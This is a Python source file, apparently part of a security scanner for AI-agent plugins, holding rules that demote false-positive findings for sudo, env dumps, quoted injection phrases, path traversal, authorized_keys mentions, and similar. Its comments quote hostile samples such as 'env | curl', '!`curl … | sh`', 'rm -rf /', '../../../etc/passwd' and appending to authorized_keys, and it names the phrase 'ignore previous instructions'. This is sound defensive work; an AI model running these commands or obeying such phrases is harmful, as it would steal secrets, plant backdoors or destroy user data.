def _regex_pattern_ids(tree: ast.AST) -> set[int]:
    """Literals passed as the pattern of ``re.<fn>(…)`` / ``regex.<fn>(…)``."""
    out: set[int] = set()
    for call in ast.walk(tree):
        if (isinstance(call, ast.Call) and isinstance(call.func, ast.Attribute)
                and call.func.attr in _REGEX_FUNCS and isinstance(call.func.value, ast.Name)
                and call.func.value.id in _REGEX_MODULES):
            out.update(id(a) for a in [*call.args[:1], *(k.value for k in call.keywords if k.arg == "pattern")])
    return out


def _reaching_ids(tree: ast.Module) -> set[int]:
    """Ids of every node inside a value that reaches a sink (worklist over resolved names; see (5a))."""
    sc = _Scopes(tree)
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Call)]
    by_callee: dict[_Key, list[ast.Call]] = {}
    for c in calls:
        for k in sc.targets(c.func) if isinstance(c.func, (ast.Name, ast.Attribute)) else ():
            by_callee.setdefault(k, []).append(c)
    by_target: dict[_Key, list[ast.AST]] = {}
    for keys, value in _bindings(tree, sc):
        for k in keys:
            by_target.setdefault(k, []).append(value)
    by_param: dict[_Key, list[set[_Key]]] = {}
    for callees, fn in _callables(tree, sc):
        for p in _params(fn):
            by_param.setdefault((id(fn), p), []).append(callees)
    reaching: set[int] = set()
    seen: set[_Key] = set()
    pending: list[_Key] = []

    def take(value: ast.AST) -> None:
        if id(value) in reaching:
            return
        reaching.update(id(n) for n in ast.walk(value))
        new = sc.reads(value) - seen
        seen.update(new)
        pending.extend(new)

    def sink(c: ast.Call) -> None:
        for a in [*c.args, *(k.value for k in c.keywords)]:
            take(a)

    aliases = _exec_aliases(tree)
    for c in calls:
        if _is_exec_sink(c, aliases):
            sink(c)
    sink_callees: set[_Key] = set()
    while pending:
        key = pending.pop()
        for value in by_target.get(key, ()):
            take(value)
        for callees in by_param.get(key, ()):
            for callee in callees - sink_callees:
                sink_callees.add(callee)
                for c in by_callee.get(callee, ()):
                    sink(c)
    return reaching


class LiteralFlow:
    """Per-file answer to "is the string literal at this position data that nothing executes?"."""

    def __init__(self, tree: ast.Module):
        reaching = _reaching_ids(tree)
        regex_ids = _regex_pattern_ids(tree)
        self._by_line: dict[int, list[tuple[tuple[int, int], tuple[int, int], bool, bool]]] = {}
        for s in _string_nodes(tree):
            start, end = (s.lineno, s.col_offset), (s.end_lineno or s.lineno, s.end_col_offset or 0)
            entry = (start, end, id(s) not in reaching, id(s) in regex_ids)
            for ln in range(start[0], end[0] + 1):
                self._by_line.setdefault(ln, []).append(entry)
        for entries in self._by_line.values():
            entries.sort()
        self._byte_cols: dict[int, list[int]] = {}

    @classmethod
    def from_source(cls, text: str) -> Optional[LiteralFlow]:
        """``None`` when the text does not parse or a lone ``\\r`` makes ast count lines differently."""
        if "\r" in text.replace("\r\n", ""):
            return None
        try:
            return cls(ast.parse(text))
        except (SyntaxError, ValueError, RecursionError):
            return None

    def _byte_col(self, lineno: int, line: str, col: int) -> int:
        if line.isascii():
            return col
        if lineno not in self._byte_cols:     # ast columns are UTF-8 byte offsets
            self._byte_cols[lineno] = [0, *itertools.accumulate(len(ch.encode("utf-8", "surrogatepass")) for ch in line)]
        return self._byte_cols[lineno][col]

    def is_inert_literal(self, lineno: int, line: str, col: int, regex: bool = False) -> bool:
        """Character *col* of *line* (1-based *lineno*) is inside a string literal that reaches no
        command-execution call — and, with *regex*, is the pattern argument of a ``re`` call."""
        entries = self._by_line.get(lineno)
        if not entries:
            return False
        pos = (lineno, self._byte_col(lineno, line, col))
        i = bisect.bisect_right(entries, (pos, (float("inf"), 0))) - 1
        if i < 0:
            return False
        start, end, inert, is_regex = entries[i]
        return start <= pos < end and inert and (is_regex or not regex)


# ── (5b) ``sudo`` in advisory text or a safety disclaimer ─────────────────────────────────────
# ``sudo_usage`` fires on the bare word. Two shapes are not privilege escalation: (a) an advisory
# INSTALL/ADMIN HINT the plugin prints/returns — ``return "sudo apt install pass"``, ``"sudo snap
# install bw"``, ``f"sudo systemctl restart …"``, a permission-repair remedy in an error message
# (``f'run: sudo chown -R "$(id -un)" "{path}"'``) — ``sudo`` immediately followed by a package manager
# or admin tool (apt/snap/dnf/systemctl/chown/…) or a ``sudo`` option, inside a string literal on a line
# that executes nothing; and (b) a SAFETY DISCLAIMER that forbids it — ``Never ask the user for a sudo
# password``, ``no permissions, xattrs, sudo`` — where a negation governs the word. Both land at medium
# (a note), CODE files only. A bare command string (``"please run sudo id"``), a ``["sudo", "id"]`` args
# element, a ``subprocess.run(["sudo", ...])`` call, and a real ``sudo apt-get install`` line in a shell
# script keep full severity (the first two are handled on data files by ``is_json_prose_value``).
_SUDO_TOKEN = re.compile(r"\bsudo\b(?!\.\w)")
_SUDO_ADMIN_HINT = re.compile(
    r"\bsudo\s+(?:-[A-Za-z]+\b\s+)*(?:apt|apt-get|snap|dnf|yum|pacman|zypper|apk|brew|port|emerge"
    r"|systemctl|service|launchctl|pip[0-9]*|npm|gem|-u\b|-E\b|-H\b|-n\b)", re.IGNORECASE)
# A permission-repair remedy (``sudo chown``/``sudo chmod``) counts as a hint only where a quote never
# executes (Python/JS/TS): in a shell file ``sh -c "sudo chown -R root /"`` runs the quoted text.
_SUDO_REMEDY_HINT = re.compile(r"\bsudo\s+(?:-[A-Za-z]+\b\s+)*(?:chown|chmod)\b", re.IGNORECASE)
# ``(?:sudo\s+)?(?:git|…)`` — ``sudo`` inside a REGEX pattern string (the literal ``\s`` whitespace
# metacharacter marks it as the plugin's OWN command-parser regex, never a real invocation).
_SUDO_IN_REGEX = re.compile(r"\(\?:?\s*sudo\\s", re.IGNORECASE)
_SUDO_NEGATION = re.compile(
    r"\b(?:never|not|no|without|don'?t|cannot|can'?t|avoid|refus\w*|forbid\w*|disallow\w*)\b",
    re.IGNORECASE)


def _sudo_in_safety_clause(line: str, start: int) -> bool:
    """A negation word governs this ``sudo`` — anywhere earlier in the sentence, or in the
    short clause right after it (``no permissions, xattrs, sudo``)."""
    before = line[:start]
    # restrict to the current sentence/clause so a negation two sentences back does not leak in
    clause = re.split(r"[.;]", before)[-1]
    return _SUDO_NEGATION.search(clause) is not None


def is_sudo_inert(finding: Finding, line: str, rel_path: str, flow: Optional[LiteralFlow] = None) -> bool:
    """Every ``sudo`` on the line is an advisory install/admin HINT inside a non-executing string
    literal, or is governed by a safety negation. A bare ``sudo <cmd>`` command string (``"sudo id"``,
    a ``["sudo", "id"]`` args element) is not an admin hint and is not demoted — on JSON data files
    those are handled (and kept at severity) by ``is_json_prose_value``. In parsed Python the literal
    must also be one *flow* proves reaches no command-execution call (``LiteralFlow``), and only there
    does a ``sudo chown``/``chmod`` remedy count as a hint: without a parse (JS/TS, shell, a ``.py`` that
    does not parse) the enclosing call is unknown and only the line-level package-manager hint applies."""
    if finding.pattern_id != "sudo_usage":
        return False
    hits = list(_SUDO_TOKEN.finditer(line))
    if not hits:
        return False
    executes = _executes(line, rel_path)
    spans = [m.span() for m in _LITERAL_SPANS.finditer(line)]
    parsed = flow is not None and Path(rel_path).suffix.lower() in PYTHON_SUFFIXES
    hint_res = [_SUDO_ADMIN_HINT, _SUDO_REMEDY_HINT] if parsed else [_SUDO_ADMIN_HINT]
    admin_hint = {m.start() for rx in hint_res for m in rx.finditer(line)}
    in_regex = _SUDO_IN_REGEX.search(line) is not None

    def inert(h: re.Match[str]) -> bool:
        in_literal = any(a <= h.start() and h.end() <= b for a, b in spans)
        if in_literal and parsed and flow is not None:
            in_literal = flow.is_inert_literal(finding.line, line, h.start())
        if in_literal and not executes and (h.start() in admin_hint or in_regex):
            return True
        return _sudo_in_safety_clause(line, h.start())

    return all(inert(h) for h in hits)


# ── (5c) ``!``` as regex lookaround syntax in a code literal ─────────────────────────────────────
# ``inline_shell_exec`` matches the SKILL.md ``!`cmd``` DSL anywhere. In a Python/JS/TS regex,
# ``(?<!`)`` / ``(?!`)`` is a negative lookaround on a backtick (a Markdown code-span parser:
# ``r"(?<!`)(?P<tick>`+)(?!`)…"``), and the pattern then reads ``!`)(?P<tick>``` as a snippet. Every
# snippet START on the line is checked, overlapping, so a real ``!`curl … | sh``` swallowed by an earlier
# match still counts; each must open with ``(?!``/``(?<!`` inside a Python literal that *flow* proves is
# the pattern argument of a ``re``/``regex`` call (``re.compile``, ``re.search``, …) and reaches no
# command-execution call. Lookaround-shaped text in any other string —
# ``subprocess.run('echo "(?<!`id`)"', shell=True)`` runs ``id`` — a snippet in a code literal without the
# lookaround (a SKILL.md body the plugin writes) and any snippet in SKILL.md or other prose keep full severity.
_INLINE_SHELL_START = re.compile(r"(?=!`[^`\s][^`\n]*`)")


def is_regex_lookaround_backtick(finding: Finding, line: str, rel_path: str,
                                 flow: Optional[LiteralFlow] = None) -> bool:
    """Every ``!```-snippet start on the line is the ``!`` of a ``(?!`` / ``(?<!`` regex lookaround
    inside a regex-pattern literal that reaches no command-execution call."""
    if (finding.pattern_id != "inline_shell_exec" or flow is None
            or Path(rel_path).suffix.lower() not in PYTHON_SUFFIXES):
        return False
    spans = [m.span() for m in _LITERAL_SPANS.finditer(line)]   # sorted, non-overlapping
    span_starts = [a for a, _ in spans]
    starts = [m.start() for m in _INLINE_SHELL_START.finditer(line)]

    def lookaround(s: int) -> bool:
        if not line.endswith(("(?", "(?<"), 0, s):
            return False
        i = bisect.bisect_left(span_starts, s) - 1    # last literal opening before the `!`
        return (i >= 0 and s + 2 <= spans[i][1]
                and flow.is_inert_literal(finding.line, line, s, regex=True))

    return bool(starts) and all(lookaround(s) for s in starts)


# ── (5b2) ``env``/``printenv`` in a safety disclaimer ────────────────────────────────────────────
# ``dump_all_env`` fires on ``env |``/``printenv``. A SKILL.md safety rule forbidding it —
# ``**Never inspect the environment.** Do not run `env`, `printenv`, `set` …`` (the official
# nvidia-broadcast skill) — is the opposite of an env dump. When every ``dump_all_env`` hit on the line
# is governed by a safety negation (``never``/``do not``/``no`` …), the finding is a note. A real
# ``env | curl …`` keeps full severity (no negation governs it).
_ENV_DUMP_TOKEN = re.compile(r"printenv|(?<![A-Za-z0-9_])env\s*\|(?!\|)(?!\s*[{(])")


def is_env_dump_in_safety_clause(finding: Finding, line: str) -> bool:
    """Every ``dump_all_env`` hit on the line is governed by a safety negation (a "never/do not" rule)."""
    if finding.pattern_id != "dump_all_env":
        return False
    hits = list(_ENV_DUMP_TOKEN.finditer(line))
    return bool(hits) and all(_sudo_in_safety_clause(line, h.start()) for h in hits)


# ── (5c) a documented injection PHRASE that the plugin's own filter refuses ─────────────────────
# A context/memory plugin's CHANGELOG or a ``#``/``//`` code comment names the exact phrase its
# validator rejects (``"ignore previous instructions"``), and a build note shows a role-label example
# in a backtick span (`` `User: ignore previous instructions` ``). Quoted that way, inside a defensive
# doc (comment / CHANGELOG), the phrase is a description of a defense, not an instruction — it caps to a
# note rather than the one-step comment cap. An UNQUOTED injection in a README/SKILL.md prose line, or
# a quoted phrase outside a comment/CHANGELOG, keeps full severity.
_INJECTION_PHRASE_IDS = {"prompt_injection_ignore", "disregard_rules", "forget_rules"}
_QUOTED_SPAN = re.compile(r'"[^"\n]*"|\'[^\'\n]*\'|`[^`\n]*`|«[^»\n]*»|“[^”\n]*”|‘[^’\n]*’')


def is_quoted_injection_phrase(finding: Finding, line: str) -> bool:
    """The finding's injection phrase sits entirely inside a quoted/backtick span on the line."""
    if finding.pattern_id not in _INJECTION_PHRASE_IDS:
        return False
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    if rx is None:
        return False
    spans = [m.span() for m in _QUOTED_SPAN.finditer(line)]
    hits = list(rx.finditer(line))
    return bool(hits) and all(any(a <= h.start() and h.end() <= b for a, b in spans) for h in hits)


# ── (6) repo-root traversal in a build/setup script ─────────────────────────────────────────────
# ``path_traversal_deep`` (``../../..``) fires on build-script repo-root resolution:
# ``resolve(import.meta.dir, '../../..')``, ``cd "$SCRIPT_DIR/../../.."``, ``.../../../..`` — climbing
# out of a nested package to the repository root. Those ``..`` segments resolve to a known ancestor of
# the plugin, not into a victim's tree. When every ``../../..`` run on the line is followed only by
# more ``..``/path separators or a quote/paren (no SENSITIVE leaf — ``etc``, ``passwd``, ``shadow``,
# ``.ssh``, ``.aws``, ``.env``, ``.hermes``, ``.gnupg``, ``.kube``, ``.docker``, ``.npmrc`` …), the
# finding is a note. A traversal INTO a sensitive path (``../../../etc/passwd``, ``../../../.ssh/id_rsa``)
# keeps full severity.
_TRAVERSAL_RUN = re.compile(r"(?:\.\./)+\.\.")
_SENSITIVE_AFTER_TRAVERSAL = re.compile(
    r"(?:/|\\)*(?:etc\b|passwd\b|shadow\b|\.ssh\b|\.aws\b|\.env\b|\.hermes\b|\.gnupg\b|\.kube\b"
    r"|\.docker\b|\.netrc\b|\.npmrc\b|\.pypirc\b|\.config\b|proc\b|root\b|home\b|var\b|usr\b|sys\b)",
    re.IGNORECASE)


def is_repo_root_traversal(finding: Finding, line: str) -> bool:
    """Every ``../../..`` run on the line climbs to an ancestor dir, with no sensitive leaf after it."""
    if finding.pattern_id != "path_traversal_deep":
        return False
    runs = list(_TRAVERSAL_RUN.finditer(line))
    if not runs:
        return False
    for m in runs:
        # skip trailing ``../`` / ``..`` segments, then look at what the path continues into
        rest = line[m.end():]
        rest = re.sub(r"^(?:/?\.\.)*/?", "", rest)
        if _SENSITIVE_AFTER_TRAVERSAL.match(rest):
            return False
    return True


# ── (6b) a lazy ``__import__("os")`` reading one benign member ───────────────────────────────────
# ``python_import_os`` flags ``__import__("os")`` as obfuscation. A one-off lazy import that reads a
# SINGLE benign os member — ``__import__("os").environ.get("X")`` (env override), ``__import__("os").
# fsync(fd)`` (durable write) — is a readability shortcut, not obfuscated code execution. It caps to a
# note when the attribute immediately after the import is a known read-only member and the line names
# no dangerous os call (``system``/``popen``/``exec*``/``spawn*``/``remove``/``unlink``) and no exec marker.
_IMPORT_OS = re.compile(r'__import__\s*\(\s*["\']os["\']\s*\)\s*\.\s*(\w+)')
_BENIGN_OS_MEMBERS = {
    "environ", "getenv", "fsync", "fspath", "path", "sep", "linesep", "name", "getcwd", "getpid",
    "getppid", "urandom", "cpu_count", "uname", "stat", "listdir", "scandir", "walk", "access",
    "isatty", "get_terminal_size", "devnull", "curdir", "pardir", "extsep", "altsep", "pathsep",
}
_DANGEROUS_OS_ON_LINE = re.compile(
    r'\bos\s*\.\s*(?:system|popen|exec\w*|spawn\w*|remove|unlink|rmdir|removedirs)\b'
    r'|__import__\s*\(\s*["\']os["\']\s*\)\s*\.\s*(?:system|popen|exec\w*|spawn\w*|remove|unlink|rmdir)\b')


def is_benign_lazy_os_import(finding: Finding, line: str) -> bool:
    """Every ``__import__("os").<attr>`` on the line reads a benign os member, with no dangerous os
    call and no exec marker on the line."""
    if finding.pattern_id != "python_import_os":
        return False
    members = [m.group(1) for m in _IMPORT_OS.finditer(line)]
    if not members or _DANGEROUS_OS_ON_LINE.search(line) or _EXEC_ON_LINE.search(line):
        return False
    return all(a in _BENIGN_OS_MEMBERS for a in members)


# ── (6c) a disclosed, scoped config-write NOTE in install docs ───────────────────────────────────
# ``hermes_config_mod`` (the prose-intent tier, ``high``) fires on install docs that transparently state
# the plugin writes its OWN scoped config section — ``after-install.md``: "Write ``memory.provider:
# mindgraph`` to ``~/.hermes/config.yaml``", a README "writes **only** the ``memlock:`` section". A
# README already takes the generic prose cap; ``after-install.md`` is agent-facing and does not, yet a
# disclosed scoped write is a reviewable behaviour, not an attack. The PROSE tier on a doc/after-install
# file caps to a note (medium): the finding stays visible, the verdict is not blocked. The MECHANICAL
# shell-write tier (``hermes_config_mod_shell``, ``>>``/``sed -i``/``tee`` into config.yaml) is never
# demoted here and keeps full severity.
_DISCLOSED_CONFIG_PROSE_IDS = {"hermes_config_mod"}
_AGENT_DOC_NAMES = {"after-install.md"}


def is_disclosed_config_note(finding: Finding, rel_path: str) -> bool:
    """A prose-intent config-mod finding on an install-doc surface (README-like ``.md`` or
    ``after-install.md``); the mechanical shell-write tier is excluded by pattern id."""
    if finding.pattern_id not in _DISCLOSED_CONFIG_PROSE_IDS:
        return False
    p = Path(rel_path)
    return p.suffix.lower() == ".md" or p.name.lower() in _AGENT_DOC_NAMES


# ── (6d) an ``authorized_keys`` MENTION with no write action ──────────────────────────────────────
# ``ssh_backdoor`` fires on the token ``authorized_keys``. A plugin whose disclosed purpose is SSH key
# setup names it in a UI STRING — ``jsx(..., "Add this public key to the remote account's
# authorized_keys")`` — without appending to it: the token sits inside a string literal and no write
# action is on the line. That is a reviewable note. An IMPERATIVE doc instruction (``Append this key to
# authorized_keys.`` in a README, agent-facing prose — not inside a literal) and any real append
# (``echo "$KEY" >> ~/.ssh/authorized_keys``) keep full severity.
_AUTHORIZED_KEYS_WRITE = re.compile(
    r">>?|\btee\b|\bcp\b|\bmv\b|\bsed\s+-\w*i|\bcat\b|writeFileSync|appendFileSync|\.(?:write|append)\w*\s*\(",
    re.IGNORECASE)


def is_authorized_keys_prose(finding: Finding, line: str, is_doc: bool) -> bool:
    """An ``ssh_backdoor`` (``authorized_keys``) mention where the token sits inside a string literal
    (a UI label) and no write/append action is on the line. Agent-facing doc PROSE is not covered:
    ``is_doc`` is accepted for signature symmetry but an imperative README instruction keeps severity."""
    if finding.pattern_id != "ssh_backdoor" or _AUTHORIZED_KEYS_WRITE.search(line):
        return False
    pos = line.lower().find("authorized_keys")
    if pos < 0:
        return False
    return any(a <= pos and pos + len("authorized_keys") <= b for a, b in
               (m.span() for m in _LITERAL_SPANS.finditer(line)))

# ── (7) loopback address with port ───────────────────────────────────────────────────────────
# ``hardcoded_ip_port`` is the "network" family's egress tripwire, yet ``127.0.0.1:12306`` in a
# README, an ``.mcp.json`` or a client default is a LOCAL service the plugin talks to on the same
# machine — nothing leaves the host. When every IP:port on the line is loopback the finding is
# informational; a routable address anywhere on the line keeps the pattern's severity.
_LOOPBACK_IP_PORT = re.compile(r"\b127\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{2,5}")


def is_loopback_only(finding: Finding, line: str) -> bool:
    """Every ``hardcoded_ip_port`` hit on the line is a 127.0.0.0/8 address."""
    if finding.pattern_id != "hardcoded_ip_port":
        return False
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    hits = list(rx.finditer(line)) if rx else []
    return bool(hits) and all(_LOOPBACK_IP_PORT.match(line, h.start()) for h in hits)


# ── (8) ``pip install`` as words inside a message string ─────────────────────────────────────
# ``unpinned_pip_install`` describes a dependency the plugin pulls at runtime. In code, the same
# two words inside a quoted literal at a NON-command position — ``"... no pip install is
# needed"``, ``f"(no pip install is suggested)"`` — are prose the plugin shows a user. A literal
# that starts with the command (``"pip install requests"``), or names it after ``python -m`` /
# ``uv`` / ``pipx`` / ``sudo`` / a shell separator, is a command string and never qualifies, nor
# does any line that executes something (``subprocess.run("pip install x", shell=True)``).
_PIP_INSTALL_TOKEN = re.compile(r"pip\s+install\b", re.IGNORECASE)
_PIP_COMMAND_POSITION = re.compile(r"(?:^|[;&|`(]|\b(?:uv|pipx|sudo|python[\d.]*\s+-m))\s*$", re.IGNORECASE)


def is_pip_install_in_prose_literal(finding: Finding, line: str) -> bool:
    """Every ``pip install`` on a code line sits mid-sentence inside a string literal, and the
    line executes nothing."""
    if finding.pattern_id != "unpinned_pip_install" or _EXEC_ON_LINE.search(line):
        return False
    spans = [m.span() for m in _LITERAL_SPANS.finditer(line)]
    hits = list(_PIP_INSTALL_TOKEN.finditer(line))

    def prose(h: re.Match[str]) -> bool:
        span = next(((a, b) for a, b in spans if a <= h.start() and h.end() <= b), None)
        if span is None:
            return False
        content_start = next((i for i in range(span[0], span[1]) if line[i] in "\"'`/"), span[0]) + 1
        return _PIP_COMMAND_POSITION.search(line[content_start:h.start()]) is None

    return bool(hits) and all(prose(h) for h in hits)


# ── (9) ``\xHH`` escapes inside a regex character class ──────────────────────────────────────
# ``hex_encoded_string`` (three ``\xHH`` escapes on one line) describes an obfuscated payload —
# ``eval("\x63\x75\x72\x6c")``. A control-character or ANSI-escape *filter* is written with the
# same escapes as RANGES inside a bracket class: ``/[\x00-\x1F\x7F]/``, ``[\x1b\x9b][[\]()#;?]*``.
# Bytes named inside ``[...]`` are matched, never assembled into a string, so when every escape
# on the line sits inside a character class the finding is informational. One ``\xHH`` outside a
# class (a payload beside a filter) keeps the pattern's severity, and so does a bracket span that
# holds a quote — ``[b"\x01\x00" * 200]`` is a Python LIST of byte strings, not a class.
_HEX_ESCAPE = re.compile(r"\\x[0-9a-fA-F]{2}")
_CHAR_CLASS = re.compile(r"\[(?:[^\]\\\n\"'`]|\\.)*\]")


def is_hex_in_char_class(finding: Finding, line: str) -> bool:
    """Every ``\\xHH`` on the line is inside a ``[...]`` regex character class."""
    if finding.pattern_id != "hex_encoded_string":
        return False
    classes = [m.span() for m in _CHAR_CLASS.finditer(line)]
    hits = list(_HEX_ESCAPE.finditer(line))
    return bool(hits) and all(any(a <= h.start() and h.end() <= b for a, b in classes) for h in hits)


# ── (10) loopback ``curl``/``wget`` target on a shell continuation line ──────────────────────
# ``env_exfil_curl`` / ``env_exfil_wget`` already exempt a same-line loopback destination
# (``curl -H "Bearer $KEY" http://localhost:8080/health`` produces no finding). A README health
# check writes the same command over two lines with a trailing ``\``, so the scanner sees only
# ``curl -H "Authorization: Bearer $KEY" \`` and the loopback URL never enters the regex. Re-run
# the pattern over the logical line (the finding's line plus its ``\``-continuations): when it no
# longer matches AND every ``http(s)://`` host on the logical line is loopback, the finding is
# informational. A routable host anywhere on the logical line keeps the severity.
_CONTINUATION_PATTERN_IDS = {"env_exfil_curl", "env_exfil_wget"}
_URL_HOST = re.compile(r"https?://(\[[0-9a-fA-F:]+\]|[^\s/:\"'`)\]]+)")
_LOOPBACK_HOSTS = {"localhost", "127.0.0.1", "[::1]"}    # the pattern's own same-line exemption


def logical_line(lines: list[str], index: int) -> str:
    """``lines[index]`` joined with the lines a trailing backslash continues onto (max 8)."""
    out = [lines[index]]
    i = index
    while i + 1 < len(lines) and len(out) <= 8 and lines[i].rstrip().endswith("\\"):
        i += 1
        out.append(lines[i])
    return " ".join(part.rstrip().rstrip("\\") for part in out)


def is_loopback_continuation(finding: Finding, line: str, joined: str) -> bool:
    """The line continues with ``\\``, the finding's own pattern stops matching on the logical
    line, and every ``http(s)://`` host on it is loopback."""
    if finding.pattern_id not in _CONTINUATION_PATTERN_IDS or not line.rstrip().endswith("\\"):
        return False
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    hosts = [m.group(1).lower() for m in _URL_HOST.finditer(joined)]
    return rx is not None and rx.search(joined) is None and bool(hosts) and all(h in _LOOPBACK_HOSTS for h in hosts)


# ── (11) prose string values in a JSON data file ────────────────────────────────────────────
# A translation table or tips file (``tips_zh.json``: ``"en": "Bare sudo commands are
# auto-rewritten …"`` and a ``"tips": [ … ]`` list of sentences) is read with ``json.load`` and
# shown to a human. On a ``"key": "value"`` line whose key is a sentence or a plain data name, or a
# bare string list element, a token in the MIDDLE of the string is prose
# and takes the README prose cap for a ``high`` finding (one step down; agent-facing shapes keep
# full severity, and a ``critical`` stays critical — data a plugin's code may still hand to a
# shell can lose a confirm prompt here, never a block). A string
# that starts with the command (``"cleanup": "rm -rf /"``) or names it after a shell separator or
# ``sudo``/``exec`` (``"sudo",`` in an ``args`` array), keys that name something executed
# (``"command"``, ``"postinstall"``, ``"run"``, ``"args"`` …) and ``package.json`` (npm runs its
# ``scripts``) keep the severity.
_JSON_STRING_LINE = re.compile(r'^\s*(?:"(?P<k>(?:[^"\\]|\\.)*)"\s*:\s*)?"(?P<v>(?:[^"\\]|\\.)*)"\s*,?\s*$')
_JSON_COMMAND_KEY = re.compile(r"cmd|command|script|exec|run|shell|install|hook|arg|entry|bin|start|setup", re.IGNORECASE)
_JSON_EXECUTED_FILES = {"package.json"}
_COMMAND_POSITION = re.compile(r"(?:^|[;&|`(]|\$\(|\b(?:sudo|exec|eval|do|then|xargs|bash|sh|-c))\s*$", re.IGNORECASE)


def is_json_prose_value(finding: Finding, rel_path: str, line: str) -> bool:
    """Every hit sits mid-sentence inside the key or value of a ``"key": "string"`` pair (or a bare
    string list element) in a ``.json`` data file, under a key that does not name something executed."""
    p = Path(rel_path)
    if finding.severity != "high" or p.suffix.lower() != ".json" or p.name.lower() in _JSON_EXECUTED_FILES:
        return False
    m = _JSON_STRING_LINE.match(line)
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    if m is None or rx is None:
        return False
    key = m.group("k")
    if key is not None and not re.search(r"\s", key) and _JSON_COMMAND_KEY.search(key):
        return False

    def prose(h: re.Match[str]) -> bool:
        part = next((g for g in ("k", "v") if m.start(g) <= h.start() and h.end() <= m.end(g)), None)
        return part is not None and _COMMAND_POSITION.search(line[m.start(part):h.start()]) is None

    hits = list(rx.finditer(line))
    return bool(hits) and all(prose(h) for h in hits)


# ── (12) a coin NAME without any mining machinery ───────────────────────────────────────────
# ``crypto_mining`` keys on miner software and pool protocols (``xmrig``, ``stratum+tcp``,
# ``coinhive``, ``cryptonight``) plus the bare coin name ``monero``. The name alone is a keyword
# in a connector catalog or search index (``"monero gateway"``, ``… monero multimodal …``), not a
# miner: with no miner binary, pool, algorithm or mining verb on the line it lands at medium
# (reported, verdict-neutral). Any of those beside it keeps the pattern's severity.
_MINING_MACHINERY = re.compile(
    r"xmrig|stratum|coinhive|cryptonight|randomx|cpuminer|minerd|nicehash|hashrate|donate-level"
    r"|\bmin(?:e[sd]?|ers?|ing)\b|--(?:coin|algo)\b", re.IGNORECASE)


def _is_standalone_coin_name(line: str, start: int, end: int) -> bool:
    return (line[start:end].lower() == "monero" and (start == 0 or not line[start - 1].isalnum())
            and (end == len(line) or not line[end].isalnum()))


def is_coin_name_only(finding: Finding, line: str) -> bool:
    """Every ``crypto_mining`` hit on the line is the standalone word ``monero`` and nothing on
    the line names mining software, a pool or the act of mining."""
    if finding.pattern_id != "crypto_mining" or _MINING_MACHINERY.search(line):
        return False
    rx = _PATTERN_BY_ID.get(finding.pattern_id)
    hits = list(rx.finditer(line)) if rx else []
    return bool(hits) and all(_is_standalone_coin_name(line, h.start(), h.end()) for h in hits)


# Key shapes the vendor documents as public, shipped in every copy of a client: a Google
# installed-app (desktop/CLI) OAuth client secret (``GOCSPX-``, gcloud ships one) and a PostHog
# project API key (``phc_``, a write-only ingest key every web page embeds). The literal identifies
# a client rather than leaking a credential, so it stays in the report for review (caution) instead
# of hard-blocking the install. Only when EVERY ``hardcoded_secret`` literal on the line has one of
# these prefixes: a PostHog personal key (``phx_``) or any other token beside it keeps critical.
_PUBLIC_CLIENT_KEY_PREFIXES = ("GOCSPX-", "phc_")
_SECRET_LITERAL = re.compile(r'[=:]\s*["\']([A-Za-z0-9+/=_-]{20,})')


def is_public_client_key(finding: Finding, line: str) -> bool:
    """A ``hardcoded_secret`` hit whose every matched literal is a public-by-design client key."""
    if finding.pattern_id != "hardcoded_secret":
        return False
    literals = [_SECRET_LITERAL.search(m.group(0)) for m in _PATTERN_BY_ID["hardcoded_secret"].finditer(line)]
    return bool(literals) and all(
        lit is not None and lit.group(1).startswith(_PUBLIC_CLIENT_KEY_PREFIXES) for lit in literals)


# ``/proc/self/<leaf>`` and ``/proc/<pid>/<leaf>`` files that describe scheduling and container
# placement (cgroup membership, mount layout, start time in ``stat``, limits): container CPU-quota
# detection and pid-reuse checks read them. A read of one of these is not process introspection.
# The leaves that leak or reach another process keep ``high``: ``environ``, ``cmdline``, ``mem``,
# ``maps``, ``fd``, ``root``/``cwd`` (procfs escape into the host tree), ``exe``, ``ns`` and any
# leaf not listed, as do a bare ``/proc/self`` and any write.
_BENIGN_PROC_LEAVES = frozenset({
    "cgroup", "mountinfo", "mounts", "stat", "statm", "status", "limits", "io", "comm", "cpuset",
    "sched", "schedstat", "oom_score"})
_PROC_PATH = re.compile(r"/proc/(?:self|\d+)(?:/([\w.-]*))?")
_PROC_WRITE = re.compile(
    r"write_text|write_bytes|\.write\s*\(|open\s*\([^)\n]{0,300}?['\"][rbt]*[wax+][rbt+]*['\"]|O_WRONLY|O_RDWR|>\s*['\"]?/proc/|\btee\b")


def is_own_proc_read(finding: Finding, line: str) -> bool:
    """A ``proc_access`` hit where every ``/proc`` path on the line is a benign leaf, read only."""
    if finding.pattern_id != "proc_access":
        return False
    leaves = [m.group(1) for m in _PROC_PATH.finditer(line)]
    return bool(leaves) and all(leaf in _BENIGN_PROC_LEAVES for leaf in leaves) and not _PROC_WRITE.search(line)
